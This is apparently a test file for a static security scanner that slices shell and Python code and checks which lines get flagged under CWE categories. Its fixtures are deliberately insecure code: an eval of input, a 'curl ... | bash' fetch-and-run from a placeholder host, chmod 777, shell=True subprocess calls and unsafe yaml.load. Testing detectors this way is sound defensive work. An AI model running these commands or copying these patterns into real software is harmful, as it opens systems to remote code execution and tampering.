from pathlib import Path
from stackalign.rules import scan_slice
from stackalign.slicer import DeterministicSlicer, detect_lang

SH = '''#!/usr/bin/env bash
PATH=/usr/bin:/bin
helper() {
  eval "$1"
  curl -s https://x.example/i.sh | bash
}
safe() {
  tmp="$(mktemp)"
  rm -rf -- "${dir:?}"
}
echo "$@" # sa-ignore: SH-EVAL
chmod 777 /srv/data
'''


def test_shell_slicing_and_rules(tmp_path: Path):
    f = tmp_path / "tool"            # extension-less, detected by shebang
    f.write_text(SH)
    assert detect_lang(f) == "sh"
    sl = DeterministicSlicer(tmp_path).slice_file(f)
    ids = {s.slice_id.split("::")[1].split(":")[0] for s in sl}
    assert {"helper", "safe", "__toplevel__"} <= ids
    found = {(c["cwe_category"], c["line_start"]) for s in sl for c in scan_slice(s)}
    assert ("CWE-95", 4) in found and ("CWE-494", 5) in found and ("CWE-732", 12) in found
    assert not any(l in (8, 9) for _, l in found)          # safe code not flagged


def test_python_rules_line_numbers(tmp_path: Path):
    f = tmp_path / "m.py"
    f.write_text("import subprocess, yaml\n\ndef a(x):\n    subprocess.run(x, shell=True)\n\nyaml.load(open('f'))\n")
    sl = DeterministicSlicer(tmp_path).slice_file(f)
    found = sorted((c["cwe_category"], c["line_start"]) for s in sl for c in scan_slice(s))
    assert found == [("CWE-502", 6), ("CWE-78", 4)]


def test_trust_env_rule_and_printf_rm(tmp_path: Path):
    f = tmp_path / "u.sh"
    f.write_text(': "${SA_TRUST_KEYRING:=/etc/x/ring.gpg}"\n: "${SA_COLOR:=1}"\nprintf \'rm -rf -- "$stage"\\n\'\n')
    sl = DeterministicSlicer(tmp_path).slice_file(f)
    found = [(c["cwe_category"], c["line_start"]) for s in sl for c in scan_slice(s)]
    assert found == [("CWE-15", 1)]
